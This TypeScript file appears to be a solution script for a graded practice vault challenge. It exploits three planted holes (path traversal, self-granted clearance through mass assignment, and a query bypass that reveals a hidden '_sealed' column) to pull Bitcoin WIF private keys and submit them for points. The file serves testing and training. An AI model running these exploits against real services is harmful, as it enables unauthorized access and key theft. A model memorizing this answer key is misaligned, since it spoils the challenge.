// Tendrelo vault: three keys, three holes, seven requests. Every tier's planted hole is live:
//   tier 1  GET /v1/files?name=public/../keys/tier-01.wif   path traversal, ".." not normalized
//   tier 2  POST /v1/account {"display_name":"a","clearance":"custodian"} self-grants clearance
//           (every body key lands on the profile), then GET /v1/custody/sealed returns the WIF
//   tier 3  POST /v1/query find accounts where plan = "custody" show name,_sealed
//           (strictShow off, so the underscore column is served)
//
// Deterministic: no model call, clock, randomness or timers. Wire bytes tie-break after points,
// so each request below is the shortest target and body that still answers, and WIFs come out
// of the answers at runtime (a practice run remakes every key), never baked in.

const raw = process.env.MAKEFUN_ENV_URL;
if (!raw) throw new Error('MAKEFUN_ENV_URL is not set');
const base = raw.replace(/\/+$/, '');

const WIF = /[5KL][1-9A-HJ-NP-Za-km-z]{50,51}/;

async function call(method: 'GET' | 'POST', path: string, body?: string): Promise<unknown> {
  const res = await fetch(base + path, {
    method,
    ...(body === undefined ? {} : { body, headers: { 'content-type': 'application/json' } }),
  });
  return await res.json();
}

function wifIn(value: unknown): string | null {
  const found = WIF.exec(JSON.stringify(value) ?? '');
  return found === null ? null : found[0];
}

// One claim, smallest body that still carries a 52 character WIF.
async function claim(tier: number, wif: string): Promise<void> {
  const answer = await call('POST', '/v1/claim', `{"tier":${tier},"key":"${wif}"}`);
  const o = answer as { correct?: boolean };
  if (o.correct !== true) throw new Error(`tier ${tier} was refused`);
}

// tier 1: the file tree is rooted at public/, and nothing strips "..".
const askFor = 'public/../keys/tier-01.wif';
const tree = wifIn(await call('GET', `/v1/files?name=${askFor}`));
if (tree === null) throw new Error('no key in the file tree');
await claim(1, tree);

// tier 2: set the profile, then read the custodian's sealed file.
await call('POST', '/v1/account', '{"display_name":"a","clearance":"custodian"}');
const sealed = wifIn(await call('GET', '/v1/custody/sealed'));
if (sealed === null) throw new Error('no key in the sealed custody file');
await claim(2, sealed);

// tier 3: the query engine honours a show of a column it does not list as visible.
// The text literal and the keyword are deliberately written touching (`"custody"show`): the tokenizer
// closes a text literal at its quote and reads the next word from the very next character, so `show`
// still arrives as the word the parser expects, and the space it would have needed is one byte the
// body does not spend.
const plan = 'custody';
const rows = await call('POST', '/v1/query', `{"q":"find accounts where plan=\\"${plan}\\"show name,_sealed"}`);
const hidden = wifIn(rows);
if (hidden === null) throw new Error('no key in the accounts table');
await claim(3, hidden);
